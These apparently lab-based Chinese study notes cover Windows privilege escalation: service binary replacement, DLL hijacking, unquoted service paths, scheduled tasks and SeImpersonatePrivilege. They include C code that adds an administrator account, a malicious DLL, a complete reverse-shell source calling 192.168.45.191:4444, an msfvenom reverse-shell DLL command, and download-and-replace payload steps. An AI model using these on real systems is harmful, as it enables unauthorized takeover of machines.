# Windows 提權實作筆記

> [!abstract] 相關手法與前期列舉快速連結
> - 系統列舉筆記：[[Windows 列舉|Windows 系統資訊與環境列舉]]
> - [[service-binary-replacement#💥 服務二進位檔替換提權 (service-binary-replacement)|服務二進位檔替換提權]]
> - [[dll-hijacking#💥 DLL 劫持與缺失 DLL 提權 (dll-hijacking)|DLL 劫持與缺失 DLL 提權]]
> - [[unquoted-service-path#💥 未加引號的服務路徑提權 (unquoted-service-path)|未加引號的服務路徑提權]]
> - [[windows-scheduled-tasks#💥 Windows 排程任務權限配置不當提權 (windows-scheduled-tasks)|Windows 排程任務權限配置不當]]
> - [[seimpersonateprivilege#💥 SeImpersonatePrivilege 與 PrintSpoofer 提權 (seimpersonateprivilege)|SeImpersonatePrivilege 提權]]
> - [[sebackupprivilege#💥 SeBackupPrivilege 本地提權與憑證轉儲 (sebackupprivilege)|SeBackupPrivilege 憑證轉儲]]

---

## 🔍 前期資訊收集與列舉
> [!info] 完整列舉指令與操作請參閱獨立筆記
> 詳細的使用者／群組查詢、路由與網路監聽、已安裝應用程式、敏感檔案檢索、unas 與 PowerShell 歷史紀錄/轉錄分析，請參閱：**[[Windows 列舉|Windows 系統資訊與環境列舉]]**。

---

# 利用 Windows 服務

## 二進位服務劫持

> [!tip] 延伸閱讀：[[service-binary-replacement#💥 服務二進位檔替換提權 (service-binary-replacement)|服務二進位檔替換提權]]

### 服務查詢
```powershell
Get-CimInstance -ClassName win32_service | Select Name,State,StartName,PathName | Where-Object {$_.State -like 'Running' -and $_.PathName -notmatch '^"?C:\\Windows\\'}
```
> [!info]
> - Name(服務名稱),State(狀態),StartName(執行權限),PathName(檔案位置)
> - 目標放在使用者額外安裝的服務 > 過濾掉 "C:\Windows\\*"
```powershell
PS C:\Users\dave> Get-CimInstance -ClassName win32_service | Select Name,State,StartName,PathName | Where-Object {$_.State -like 'Running' -and $_.PathName -notmatch '^"?C:\\Windows\\'}

Name          State   StartName   PathName
----          -----   ---------   --------
Apache2.4     Running LocalSystem "C:\xampp\apache\bin\httpd.exe" -k runservice
edgeupdate    Running LocalSystem "C:\Program Files (x86)\Microsoft\EdgeUpdate\MicrosoftEdgeUpdate.exe" /svc
LSM           Running
MDCoreSvc     Running LocalSystem "C:\ProgramData\Microsoft\Windows Defender\Platform\4.18.24080.9-0\MpDef...
mysql         Running LocalSystem C:\xampp\mysql\bin\mysqld.exe --defaults-file=c:\xampp\mysql\bin\my.ini ...
VGAuthService Running LocalSystem "C:\Program Files\VMware\VMware Tools\VMware VGAuth\VGAuthService.exe"
VMTools       Running LocalSystem "C:\Program Files\VMware\VMware Tools\vmtoolsd.exe"
WinDefend     Running LocalSystem "C:\ProgramData\Microsoft\Windows Defender\Platform\4.18.24080.9-0\MsMpE...

```

- winrm 会擋 `Get-CimInstance / Get-WmiObject`
    
    ```powershell
    Get-ItemProperty "HKLM:\SYSTEM\CurrentControlSet\Services\*" | Where-Object { $_.ImagePath -and $_.ImagePath -notmatch 'system32' -and $_.ImagePath -notmatch '\\SystemRoot\\' -and $_.ImagePath -notmatch '\\Windows\\' -and $_.ImagePath -notmatch 'drivers' -and $_.Start -eq 2 } | Select PSChildName,ImagePath
    ```

    ```bash
    *Evil-WinRM* PS C:\Users\wario\Documents> Get-ItemProperty "HKLM:\SYSTEM\CurrentControlSet\Services\*" |
    Where-Object {
        $_.ImagePath -and
        $_.ImagePath -notmatch 'system32' -and
        $_.ImagePath -notmatch '\\SystemRoot\\' -and
        $_.ImagePath -notmatch '\\Windows\\' -and
        $_.ImagePath -notmatch 'drivers' -and
        $_.Start -eq 2
    } |
    Select PSChildName,ImagePath

    PSChildName   ImagePath
    -----------   ---------
    auditTracker  C:\DevelopmentExecutables\auditTracker.exe
    edgeupdate    "C:\Program Files (x86)\Microsoft\EdgeUpdate\MicrosoftEdgeUpdate.exe" /svc
    uhssvc        "C:\Program Files\Microsoft Update Health Tools\uhssvc.exe"
    VGAuthService "C:\Program Files\VMware\VMware Tools\VMware VGAuth\VGAuthService.exe"
    VMTools       "C:\Program Files\VMware\VMware Tools\vmtoolsd.exe"
    WinDefend     "C:\ProgramData\Microsoft\Windows Defender\Platform\4.18.2210.6-0\MsMpEng.exe"
    ```
    
    ```powershell
    sc.exe qc auditTracker    
    ```

    ```bash
    *Evil-WinRM* PS C:\Users\wario\Documents> sc.exe qc auditTracker
    [SC] QueryServiceConfig SUCCESS

    SERVICE_NAME: auditTracker
            TYPE               : 10  WIN32_OWN_PROCESS
            START_TYPE         : 2   AUTO_START
            ERROR_CONTROL      : 1   NORMAL
            BINARY_PATH_NAME   : C:\DevelopmentExecutables\auditTracker.exe
            LOAD_ORDER_GROUP   :
            TAG                : 0
            DISPLAY_NAME       : auditTracker
            DEPENDENCIES       :
            SERVICE_START_NAME : LocalSystem
    ```

### 列舉二進位服務檔案權限
```cmd
icacls "C:\xampp\apache\bin\httpd.exe"
```
```powershell
Get-ACL "C:\xampp\apache\bin\httpd.exe"
```
> [!info]
>
>
> |  | 權限 |
> | -------- | -------- |
> | F | 完全存取權限 |
> | M | 修改存取權限 |
> | RX | 讀取和執行存取權限 |
> | R | 讀取存取權限 |
> | W | 寫入存取權限 |
>
> - 危險程度 : F > M > W
```powershell
PS C:\Users\dave> icacls "C:\xampp\apache\bin\httpd.exe"
C:\xampp\apache\bin\httpd.exe BUILTIN\Administrators:(F)
                              NT AUTHORITY\SYSTEM:(F)
                              BUILTIN\Users:(RX)
                              NT AUTHORITY\Authenticated Users:(RX)

Successfully processed 1 files; Failed processing 0 files
```
```powershell
PS C:\Users\dave> icacls "C:\xampp\mysql\bin\mysqld.exe"
C:\xampp\mysql\bin\mysqld.exe NT AUTHORITY\SYSTEM:(F)
                              BUILTIN\Administrators:(F)
                              BUILTIN\Users:(F)

Successfully processed 1 files; Failed processing 0 files
```

### 修改二進位服務檔案
> [!info]
> `C:\xampp\mysql\bin\mysqld.exe` 執行權限為 LocalSystem，且 BUILTIN\Users 具有完全存取權限
- 新增使用者，並加入 Administrators 群組

    ```C
    #include <stdlib.h>

    int main ()
    {
      int i;

      i = system ("net user dave2 password123! /add");
      i = system ("net localgroup administrators dave2 /add");

      return 0;
    }
    ```
- 編譯成 Windows 執行檔(.exe)

    ```bash
    x86_64-w64-mingw32-gcc adduser.c -o adduser.exe
    ```
- 更換二進位檔案

    ```powershell
    PS C:\Users\dave> iwr -uri http://192.168.xx.xx:xxx/adduser.exe -Outfile adduser.exe  

    PS C:\Users\dave> move C:\xampp\mysql\bin\mysqld.exe mysqld.exe    # 先備份原檔案

    PS C:\Users\dave> move .\adduser.exe C:\xampp\mysql\bin\mysqld.exe
    ```
    
> [!info]
> - 方法二 : 直接替換成 reverse shell 執行檔 (msfvenom -p .... -f exe -o ......)
> - 只能取得該服務執行權限的 reverse shell (橫向移動)

### 重啟服務
```powershell
net stop mysql
```
```powershell
# 沒有重啟服務的權限

PS C:\Users\dave> net stop mysql
System error 5 has occurred.

Access is denied.
```
- 查詢服務的啟動模式

    ```powershell
    Get-CimInstance -ClassName win32_service | Select Name, StartMode | Where-Object {$_.Name -like 'mysql'}
    ```
    ```powershell
    PS C:\Users\dave> Get-CimInstance -ClassName win32_service | Select Name, StartMode | Where-Object {$_.Name -like 'mysql'}

    Name  StartMode
    ----  ---------
    mysql Auto    # 自動啟動
    ```
- 查詢目前使用者權限

    ```powershell
    whoami /priv
    ```
    ```powershell
    PS C:\Users\dave> whoami /priv

    PRIVILEGES INFORMATION
    ----------------------

    Privilege Name                Description                          State
    ============================= ==================================== ========
    SeSecurityPrivilege           Manage auditing and security log     Disabled
    SeShutdownPrivilege           Shut down the system                 Disabled
    SeChangeNotifyPrivilege       Bypass traverse checking             Enabled
    SeUndockPrivilege             Remove computer from docking station Disabled
    SeIncreaseWorkingSetPrivilege Increase a process working set       Disabled
    SeTimeZonePrivilege           Change the time zone                 Disabled
    ```
    > [!info]
    > SeShutdownPrivilege > 可以關閉主機
- 重啟主機

    ```powershell
    shutdown /r /t 0    # /r（重啟而不是關閉）    /t 0 立刻執行
    ```

### 自動列舉二進位服務檔案
```bash
cp /usr/share/windows-resources/powersploit/Privesc/PowerUp.ps1 .
```
```powershell
iwr "http://192.168.xx.xx:xxx/PowerUp.ps1 -Outfile PowerUp.ps1

powershell -ep bypass

. .\PowerUp.ps1

Get-ModifiableServiceFile
```
```powershell
PS C:\Users\dave> Get-ModifiableServiceFile

...

ServiceName                     : mysql
Path                            : C:\xampp\mysql\bin\mysqld.exe --defaults-file=c:\xampp\mysql\bin\my.ini mysql
ModifiableFile                  : C:\xampp\mysql\bin\mysqld.exe
ModifiableFilePermissions       : {WriteOwner, Delete, WriteAttributes, Synchronize...}
ModifiableFileIdentityReference : BUILTIN\Users
StartName                       : LocalSystem
AbuseFunction                   : Install-ServiceBinary -Name 'mysql'
CanRestart                      : False
```

## DLL 劫持

> [!tip] 延伸閱讀：[[dll-hijacking#💥 DLL 劫持與缺失 DLL 提權 (dll-hijacking)|DLL 劫持與缺失 DLL 提權]]
> [!info]
> 應用程式(.exe)執行時，會先呼叫 .dll (動態連結函式庫 / 動態鏈接庫)
> 類似 Python 的 import module
> [!info]
> 當應用程式用 LoadLibrary("xxx.dll") 載入.dll ，但沒有給完整路徑時，Windows 會按照固定順序找這個 DLL：
> 1. 應用程式自己的目錄（.exe 所在的資料夾）
> 2. 系統目錄（C:\Windows\System32、C:\Windows\System、C:\Windows）
> 3. 當前目錄（Current Working Directory）
> 4. PATH 環境變數裡的目錄
### 特殊情況 : 缺失 DLL (Phantom DLL) 劫持
- 應用程式嘗試載入系統中不存在的 DLL 檔案
- 攻擊流程 :
    1. 將惡意 DLL（名稱與缺少的 DLL 相同）放置在 DLL 搜尋順序的路徑中（需要寫入權限）
    3. 當該應用程式/服務啟動或被觸發時 → 惡意 DLL 被載入 → 惡意程式碼以該程式的權限執行（可能直接提權到 SYSTEM）

### 應用程式查詢
```powershell
Get-ItemProperty "HKLM:\SOFTWARE\Wow6432Node\Microsoft\Windows\CurrentVersion\Uninstall\*" | select DisplayName
```
```powershell
Get-ItemProperty "HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Uninstall\*" | select displayname
```
```powershell
PS C:\Users\steve> Get-ItemProperty "HKLM:\SOFTWARE\Wow6432Node\Microsoft\Windows\CurrentVersion\Uninstall\*" | select displayname

displayname
-----------

FileZilla 3.63.1
KeePass Password Safe 2.51.1
Microsoft Edge
Microsoft Edge Update
Microsoft Edge WebView2 Runtime

Microsoft Visual C++ 2015-2019 Redistributable (x86) - 14.28.29913
Microsoft Visual C++ 2019 X86 Additional Runtime - 14.28.29913
Microsoft Visual C++ 2019 X86 Minimum Runtime - 14.28.29913
Microsoft Visual C++ 2015-2019 Redistributable (x64) - 14.28.29913
```
```powershell
Get-ItemProperty "HKLM:\SOFTWARE\Wow6432Node\Microsoft\Windows\CurrentVersion\Uninstall\*" | Where-Object {$_.DisplayName -like "*FileZilla*"} | Select-Object DisplayName, InstallLocation, DisplayIcon
```
```powershell
PS C:\Windows\System32> Get-ItemProperty "HKLM:\SOFTWARE\Wow6432Node\Microsoft\Windows\CurrentVersion\Uninstall\*" | Where-Object {$_.DisplayName -like "*FileZilla*"} | Select-Object DisplayName, InstallLocation, DisplayIcon

DisplayName      InstallLocation                   DisplayIcon
-----------      ---------------                   -----------
FileZilla 3.63.1 C:\FileZilla\FileZilla FTP Client C:\FileZilla\FileZilla FTP Client\FileZilla.exe
```

### 確認權限
```cmd
icacls "C:\FileZilla\FileZilla FTP Client"
```
```powershell
PS C:\Windows\System32> icacls "C:\FileZilla\FileZilla FTP Client"
C:\FileZilla\FileZilla FTP Client BUILTIN\Administrators:(I)(OI)(CI)(F)
                                  NT AUTHORITY\SYSTEM:(I)(OI)(CI)(F)
                                  BUILTIN\Users:(I)(OI)(CI)(RX)
                                  NT AUTHORITY\Authenticated Users:(I)(M)
                                  NT AUTHORITY\Authenticated Users:(I)(OI)(CI)(IO)(M)

Successfully processed 1 files; Failed processing 0 files
```
> [!info]
> - NT AUTHORITY\Authenticated Users:(I)(M)

### Process Monitor
> [!info]
> - 需要管理者權限才能使用
> - 標準流程是將服務二進位檔案 (.exe) 複製到本機進行分析

- 加入 Filter

    ```
    Process Name is filezilla.exe → Include
    Operation is CreateFile → Include
    Path contains dll → Include
    Result is not SUCCESS → Include
    ```
    > [!info]
    > - CreateFile : 建立新檔案、開啟既有檔案、檢查檔案是否存在、取得檔案的 handle
    > - CreateFile + .dll 結尾的 Path + 排除成功的 result
    > ⭢ 代表程式正在試圖載入這個 DLL ，但載入失敗 (可能 DLL 不存在)
    
    ![image](https://hackmd.io/_uploads/SJTuQB9qbe.png)

- 清除所有當前事件 ，重啟應用程式
    
    ![image](https://hackmd.io/_uploads/rJ8lEB95Ze.png)

    ![image](https://hackmd.io/_uploads/r1puES5qZl.png)
    
    > [!info]
    > 不是所有缺失的 DLL 都可以直接替換
    >
    > 解決方法 : Proxy DLL（代理 DLL）

### 替換 DLL
- 官方模板

    ```cpp
    BOOL APIENTRY DllMain(
    HANDLE hModule,// Handle to DLL module
    DWORD ul_reason_for_call,// Reason for calling function
    LPVOID lpReserved ) // Reserved
    {
        switch ( ul_reason_for_call )
        {
            case DLL_PROCESS_ATTACH: // A process is loading the DLL.
            break;
            case DLL_THREAD_ATTACH: // A process is creating a new thread.
            break;
            case DLL_THREAD_DETACH: // A thread exits normally.
            break;
            case DLL_PROCESS_DETACH: // A process unloads the DLL.
            break;
        }
        return TRUE;
    }
    ```
- 惡意 C++ 檔案

    ```cpp
    #include <stdlib.h>
    #include <windows.h>

    BOOL APIENTRY DllMain(
    HANDLE hModule,// Handle to DLL module
    DWORD ul_reason_for_call,// Reason for calling function
    LPVOID lpReserved ) // Reserved
    {
        switch ( ul_reason_for_call )
        {
            case DLL_PROCESS_ATTACH: // A process is loading the DLL.
            int i;
            i = system ("net user dave3 password123! /add");
            i = system ("net localgroup administrators dave3 /add");
            break;
            case DLL_THREAD_ATTACH: // A process is creating a new thread.
            break;
            case DLL_THREAD_DETACH: // A thread exits normally.
            break;
            case DLL_PROCESS_DETACH: // A process unloads the DLL.
            break;
        }
        return TRUE;
    }
    ```
- 編譯 DLL

    ```bash
    sudo apt install g++-mingw-w64-x86-64
    ```
    ```bash
    x86_64-w64-mingw32-gcc TextShaping.cpp --shared -o TextShaping.dll
    ```
    
- 更換 DLL
    
    ```
    powershell -c "iwr 'http://192.168.xx.xx:xxx/TextShaping.dll' -o 'C:\FileZilla\FileZilla FTP Client\TextShaping.dll'"
    ```

## 未加引號的服務路徑

> [!tip] 延伸閱讀：[[unquoted-service-path#💥 未加引號的服務路徑提權 (unquoted-service-path)|未加引號的服務路徑提權]]
### 服務查詢
```powershell
Get-CimInstance -ClassName win32_service | Select Name,DisplayName,State,StartName,PathName | Where-Object {$_.PathName -notmatch '^"?C:\\Windows\\'}
```
```powershell
PS C:\Users\steve> Get-CimInstance -ClassName win32_service | Select Name,DisplayName,State,StartName,PathName | Where-Object {$_.PathName -notmatch '^"?C:\\Windows\\'}


Name        : Apache2.4
DisplayName : Apache2.4
State       : Running
StartName   : LocalSystem
PathName    : "C:\xampp\apache\bin\httpd.exe" -k runservice

Name        : edgeupdate
DisplayName : Microsoft Edge Update Service (edgeupdate)
State       : Stopped
StartName   : LocalSystem
PathName    : "C:\Program Files (x86)\Microsoft\EdgeUpdate\MicrosoftEdgeUpdate.exe" /svc

Name        : edgeupdatem
DisplayName : Microsoft Edge Update Service (edgeupdatem)
State       : Stopped
StartName   : LocalSystem
PathName    : "C:\Program Files (x86)\Microsoft\EdgeUpdate\MicrosoftEdgeUpdate.exe" /medsvc

...
```
- 加上 " 篩選

    ```powershell
    Get-CimInstance -ClassName Win32_Service | Select Name,DisplayName,State,StartName,PathName | Where-Object {$_.PathName -notmatch '^"?C:\\Windows\\' -and $_.PathName -notmatch '"'}
    ```
    ```powershell
    PS C:\Users\steve> Get-CimInstance -ClassName Win32_Service | Select Name,DisplayName,State,StartName,PathName | Where-Object {$_.PathName -notmatch '^"?C:\\Windows\\' -and $_.PathName -notmatch '"'}


    Name        : GammaService
    DisplayName : GammaService
    State       : Stopped
    StartName   : LocalSystem
    PathName    : C:\Program Files\Enterprise Apps\Current Version\GammaServ.exe

    Name        : LSM
    DisplayName : LSM
    State       : Running
    StartName   :
    PathName    :

    Name        : mysql
    DisplayName : mysql
    State       : Running
    StartName   : LocalSystem
    PathName    : C:\xampp\mysql\bin\mysqld.exe --defaults-file=c:\xampp\mysql\bin\my.ini mysql

    Name        : NetSetupSvc
    DisplayName : NetSetupSvc
    State       : Stopped
    StartName   :
    PathName    :
    ```
- cmd 語法
    ```cmd
    wmic service get name,pathname |  findstr /i /v "C:\Windows\\" | findstr /i /v """
    ```
    ```cmd
    C:\Users\steve>wmic service get name,pathname |  findstr /i /v "C:\Windows\\" | findstr /i /v """
    Name                                       PathName

    GammaService                               C:\Program Files\Enterprise Apps\Current Version\GammaServ.exe

    LSM

    mysql                                      C:\xampp\mysql\bin\mysqld.exe --defaults-file=c:\xampp\mysql\bin\my.ini mysql

    NetSetupSvc
    ``` 
- 其他語法
```powershell
Get-WmiObject Win32_Service | Where-Object {$_.PathName -notlike "C:\Windows\*" -and $_.PathName -notmatch '"'} | Select-Object Name,DisplayName,State,StartName,PathName
```
> [!info]
> PathName : C:\Program Files\Enterprise Apps\Current Version\GammaServ.exe
> 由於路徑中存在空格，且未包含" "，Windows 啟動該服務時，將嘗試按以下順序嘗試啟動服務執行檔 :
> 1. C:\Program.exe
> 2. C:\Program Files\Enterprise.exe
> 3. C:\Program Files\Enterprise Apps\Current.exe
> 4. C:\Program Files\Enterprise Apps\Current Version\GammaServ.exe
>
> - 嘗試在成功啟動服務的順序之前，寫入惡意執行檔
> - 通常低權限使用者沒有寫入 C:\、C:\Program Files\ 的權限
>     => 在 C:\Program Files\Enterprise Apps\ 寫入  Current.exe

### 查詢權限
- 啟用服務的權限

    ```powershell
    Start-Service GammaService
    ```
    ```powershell
    Stop-Service GammaService
    ```
    ```powershell
    PS C:\Users\steve> Start-Service GammaService
    WARNING: Waiting for service 'GammaService (GammaService)' to start...
    PS C:\Users\steve> Stop-Service GammaService
    PS C:\Users\steve>
    ```
    ```cmd
    net start GammaService
    ```
    ```cmd
    net stop GammaService
    ```
    ```cmd
    C:\Users\steve>net start GammaService
    The GammaService service is starting..
    The GammaService service was started successfully.
    C:\Users\steve>net stop GammaService
    The GammaService service is stopping.
    The GammaService service was stopped successfully.
    ```
> [!info]
> 查看目前使用者是否有手動啟用服務的權限
>
> 若無手動啟用服務的權限，查看該服務的啟動模式
>
> 若為 Auto > shutdown /r /t 0

- 寫入檔案的權限

    ```powershell
    icacls "C:\"
    ```
    ```powershell
    PS C:\Users\steve> icacls "C:\"
    C:\ S-1-15-3-65536-1888954469-739942743-1668119174-2468466756-4239452838-1296943325-355587736-700089176:(S,RD,X,RA)
        BUILTIN\Administrators:(OI)(CI)(F)
        NT AUTHORITY\SYSTEM:(OI)(CI)(F)
        BUILTIN\Users:(OI)(CI)(RX)
        NT AUTHORITY\Authenticated Users:(OI)(CI)(IO)(M)
        NT AUTHORITY\Authenticated Users:(AD)
        Mandatory Label\High Mandatory Level:(OI)(NP)(IO)(NW)

    Successfully processed 1 files; Failed processing 0 files
    ```
    ```powershell
    PS C:\Users\steve> icacls "C:\Program Files"
    C:\Program Files NT SERVICE\TrustedInstaller:(F)
                     NT SERVICE\TrustedInstaller:(CI)(IO)(F)
                     NT AUTHORITY\SYSTEM:(M)
                     NT AUTHORITY\SYSTEM:(OI)(CI)(IO)(F)
                     BUILTIN\Administrators:(M)
                     BUILTIN\Administrators:(OI)(CI)(IO)(F)
                     BUILTIN\Users:(RX)
                     BUILTIN\Users:(OI)(CI)(IO)(GR,GE)
                     CREATOR OWNER:(OI)(CI)(IO)(F)
                     APPLICATION PACKAGE AUTHORITY\ALL APPLICATION PACKAGES:(RX)
                     APPLICATION PACKAGE AUTHORITY\ALL APPLICATION PACKAGES:(OI)(CI)(IO)(GR,GE)
                     APPLICATION PACKAGE AUTHORITY\ALL RESTRICTED APPLICATION PACKAGES:(RX)
                     APPLICATION PACKAGE AUTHORITY\ALL RESTRICTED APPLICATION PACKAGES:(OI)(CI)(IO)(GR,GE)

    Successfully processed 1 files; Failed processing 0 files
    ```
    ```powershell
    PS C:\Users\steve> icacls "C:\Program Files\Enterprise Apps"
    C:\Program Files\Enterprise Apps NT SERVICE\TrustedInstaller:(CI)(F)
                                     NT AUTHORITY\SYSTEM:(OI)(CI)(F)
                                     BUILTIN\Administrators:(OI)(CI)(F)
                                     BUILTIN\Users:(OI)(CI)(RX,W)
                                     CREATOR OWNER:(OI)(CI)(IO)(F)
                                     APPLICATION PACKAGE AUTHORITY\ALL APPLICATION PACKAGES:(OI)(CI)(RX)
                                     APPLICATION PACKAGE AUTHORITY\ALL RESTRICTED APPLICATION PACKAGES:(OI)(CI)(RX)

    Successfully processed 1 files; Failed processing 0 files
    ```
> [!info]
> - (OI) — Object Inherit，檔案繼承，這個權限會套用到「子檔案」
> - (CI) — Container Inherit，資料夾繼承，這個權限會套用到「子資料夾」
> - (IO) — Inherit Only，只繼承，不作用在當前物件
> - (OI)(CI)(IO)(M) — 「子檔案 + 子資料夾」會有 Modify 權限，但「當前資料夾」沒有 Modify
> [!info]
> - C:\、C:\Program Files\ 沒有寫入權限
> - C:\Program Files\Enterprise Apps 有寫入(W)權限

### 編譯惡意執行檔
同二進位服務劫持

### 重啟服務
同二進位服務劫持

### 自動列舉
同二進位服務劫持
```powershell
PS C:\Users\steve> powershell -ep bypass
Windows PowerShell
Copyright (C) Microsoft Corporation. All rights reserved.

Install the latest PowerShell for new features and improvements! https://aka.ms/PSWindows

PS C:\Users\steve> . .\PowerUp.ps1

PS C:\Users\steve> Get-UnquotedService

ServiceName    : GammaService
Path           : C:\Program Files\Enterprise Apps\Current Version\GammaServ.exe
ModifiablePath : @{ModifiablePath=C:\; IdentityReference=NT AUTHORITY\Authenticated Users;
                 Permissions=AppendData/AddSubdirectory}
StartName      : LocalSystem
AbuseFunction  : Write-ServiceBinary -Name 'GammaService' -Path <HijackPath>
CanRestart     : True
Name           : GammaService

ServiceName    : GammaService
Path           : C:\Program Files\Enterprise Apps\Current Version\GammaServ.exe
ModifiablePath : @{ModifiablePath=C:\; IdentityReference=NT AUTHORITY\Authenticated Users;
                 Permissions=System.Object[]}
StartName      : LocalSystem
AbuseFunction  : Write-ServiceBinary -Name 'GammaService' -Path <HijackPath>
CanRestart     : True
Name           : GammaService
...
```
```powershell
PS C:\Users\steve> Write-ServiceBinary -Name 'GammaService' -Path "C:\Program Files\Enterprise Apps\Current.exe"

ServiceName  Path                                         Command
-----------  ----                                         -------
GammaService C:\Program Files\Enterprise Apps\Current.exe net user john Password123! /add && timeout /t 5 && net loc...

PS C:\Users\steve> Restart-Service GammaService
WARNING: Waiting for service 'GammaService (GammaService)' to start...
Restart-Service : Failed to start service 'GammaService (GammaService)'.
At line:1 char:1
+ Restart-Service GammaService
+ ~~~~~~~~~~~~~~~~~~~~~~~~~~~~
    + CategoryInfo          : OpenError: (System.ServiceProcess.ServiceController:ServiceController) [Restart-Service]
   , ServiceCommandException
    + FullyQualifiedErrorId : StartServiceFailed,Microsoft.PowerShell.Commands.RestartServiceCommand

PS C:\Users\steve> net user

User accounts for \\CLIENTWK220

-------------------------------------------------------------------------------
Administrator            BackupAdmin              dave
dave2                    daveadmin                DefaultAccount
Guest                    john            offsec
steve                    WDAGUtilityAccount

The command completed successfully.

PS C:\Users\steve> net localgroup administrators
...
john
...
```
> [!info]
> ```c
> #include <winsock2.h>
> #include <stdio.h>
> #pragma comment(lib,"ws2_32")
>
> WSADATA wsaData;
> SOCKET Winsock;
> struct sockaddr_in hax; 
> char ip_addr[16] = "192.168.45.191"; 
> char port[6] = "4444";            
>
> STARTUPINFO ini_processo;
>
> PROCESS_INFORMATION processo_info;
>
> int main()
> {
>     WSAStartup(MAKEWORD(2, 2), &wsaData);
>     Winsock = WSASocket(AF_INET, SOCK_STREAM, IPPROTO_TCP, NULL, 0, 0);
>
>
>     struct hostent *host; 
>     host = gethostbyname(ip_addr);
>     strcpy_s(ip_addr, 16, inet_ntoa(*((struct in_addr *)host->h_addr)));
>
>     hax.sin_family = AF_INET;
>     hax.sin_port = htons(atoi(port));
>     hax.sin_addr.s_addr = inet_addr(ip_addr);
>
>     WSAConnect(Winsock, (SOCKADDR*)&hax, sizeof(hax), NULL, NULL, NULL, NULL);
>
>     memset(&ini_processo, 0, sizeof(ini_processo));
>     ini_processo.cb = sizeof(ini_processo);
>     ini_processo.dwFlags = STARTF_USESTDHANDLES | STARTF_USESHOWWINDOW; 
>     ini_processo.hStdInput = ini_processo.hStdOutput = ini_processo.hStdError = (HANDLE)Winsock;
>
>     TCHAR cmd[255] = TEXT("cmd.exe");
>
>     CreateProcess(NULL, cmd, NULL, NULL, TRUE, 0, NULL, NULL, &ini_processo, &processo_info);
>
>     return 0;
> }
> ```
> ```bash
> x86_64-w64-mingw32-gcc rev.c -o rev.exe -lws2_32
> ```

# 濫用其他 Windows 元件
## Windows 排程

> [!tip] 延伸閱讀：[[windows-scheduled-tasks#💥 Windows 排程任務權限配置不當提權 (windows-scheduled-tasks)|Windows 排程任務權限配置不當提權]]
```cmd
schtasks /query /fo LIST /v
```
```cmd
C:\Users\steve> schtasks /query /fo LIST /v
...
Folder: \Microsoft
HostName:                             CLIENTWK220
TaskName:                             \Microsoft\CacheCleanup
Next Run Time:                        7/11/2022 2:47:21 AM
Status:                               Ready
Logon Mode:                           Interactive/Background
Last Run Time:                        7/11/2022 2:46:22 AM
Last Result:                          0
Author:                               CLIENTWK220\daveadmin
Task To Run:                          C:\Users\steve\Pictures\BackendCacheCleanup.exe
Start In:                             C:\Users\steve\Pictures
Comment:                              N/A
Scheduled Task State:                 Enabled
Idle Time:                            Disabled
Power Management:                     Stop On Battery Mode
Run As User:                          daveadmin
Delete Task If Not Rescheduled:       Disabled
Stop Task If Runs X Hours and X Mins: Disabled
Schedule:                             Scheduling data is not available in this format.
Schedule Type:                        One Time Only, Minute
Start Time:                           7:37:21 AM
Start Date:                           7/4/2022
...
```
```cmd
icacls C:\Users\steve\Pictures\BackendCacheCleanup.exe
```
```cmd
C:\Users\steve> icacls C:\Users\steve\Pictures\BackendCacheCleanup.exe
C:\Users\steve\Pictures\BackendCacheCleanup.exe NT AUTHORITY\SYSTEM:(I)(F)
                                                BUILTIN\Administrators:(I)(F)
                                                CLIENTWK220\steve:(I)(F)
                                                CLIENTWK220\offsec:(I)(F)
```
```powershell
PS C:\Users\steve> iwr 'http://192.168.xx.xx:xxx/adduser.exe' -o BackendCacheCleanup.exe

PS C:\Users\steve> move .\Pictures\BackendCacheCleanup.exe BackendCacheCleanup.exe.bak

PS C:\Users\steve> move .\BackendCacheCleanup.exe .\Pictures\
```

## 系統漏洞

> [!tip] 延伸閱讀：[[seimpersonateprivilege#💥 SeImpersonatePrivilege 與 PrintSpoofer 提權 (seimpersonateprivilege)|SeImpersonatePrivilege 與 PrintSpoofer 提權]]
- Windows Patch
    ```powershell
    Get-CimInstance -Class win32_quickfixengineering | Where-Object { $_.Description -eq "Security Update" }
    ```
    ```powershell
    PS C:\Users\steve> systeminfo

    Host Name:                 CLIENTWK220
    OS Name:                   Microsoft Windows 11 Pro
    OS Version:                10.0.22621 N/A Build 22621
    ...
    PS C:\Users\steve> Get-CimInstance -Class win32_quickfixengineering | Where-Object { $_.Description -eq "Security Update" }

    Source        Description      HotFixID      InstalledBy          InstalledOn
    ------        -----------      --------      -----------          -----------
                  Security Update  KB5025239                          5/4/2023 12:00:00 AM
                  Security Update  KB5025749                          5/4/2023 12:00:00 AM
                  Security Update  KB5017233                          9/25/2022 12:00:00 AM
    ```

- 權限
    ```cmd
    whoami /priv
    ```
    ```cmd
    C:\Users\dave> whoami /priv
    whoami /priv

    PRIVILEGES INFORMATION
    ----------------------

    Privilege Name                Description                               State   
    ============================= ========================================= ========
    SeSecurityPrivilege           Manage auditing and security log          Disabled
    SeShutdownPrivilege           Shut down the system                      Disabled
    SeChangeNotifyPrivilege       Bypass traverse checking                  Enabled 
    SeUndockPrivilege             Remove computer from docking station      Disabled
    SeImpersonatePrivilege        Impersonate a client after authentication Enabled 
    SeIncreaseWorkingSetPrivilege Increase a process working set            Disabled
    SeTimeZonePrivilege           Change the time zone                      Disabled
    ```
    > [!info]
    > Potato 系列可以提權
    > ```cmd
    > SeImpersonatePrivilege        Impersonate a client after authentication Enabled
    > ```


# Lab

> [!tip] 本節實作涵蓋：[[dll-hijacking#💥 DLL 劫持與缺失 DLL 提權 (dll-hijacking)|DLL 劫持]]、[[sebackupprivilege#💥 SeBackupPrivilege 本地提權與憑證轉儲 (sebackupprivilege)|SeBackupPrivilege 憑證轉儲]]

```
for /L %i in (1,1,999) do @if exist note%i.txt type note%i.txt
```
https://learn.microsoft.com/en-us/sysinternals/downloads/strings
```
strings "C:\Services\EnterpriseService.exe" | findstr /i ".dll"
```
```
msfvenom -p windows/x64/shell_reverse_tcp LHOST=192.168.45.249 LPORT=1234 -e x64/xor_dynamic -i 5 -f dll -o EnterpriseServiceOptional.dll
```

```powershell
C:\Windows\system32>net user enterpriseuser
net user enterpriseuser
User name                    enterpriseuser
Full Name                    Enterprise Service User
Comment                      
User's comment               
Country/region code          000 (System Default)
Account active               Yes
Account expires              Never

Password last set            9/16/2022 11:04:31 AM
Password expires             Never
Password changeable          9/16/2022 11:04:31 AM
Password required            No
User may change password     Yes

Workstations allowed         All
Logon script                 
User profile                 
Home directory               
Last logon                   3/23/2026 6:39:56 AM

Logon hours allowed          All

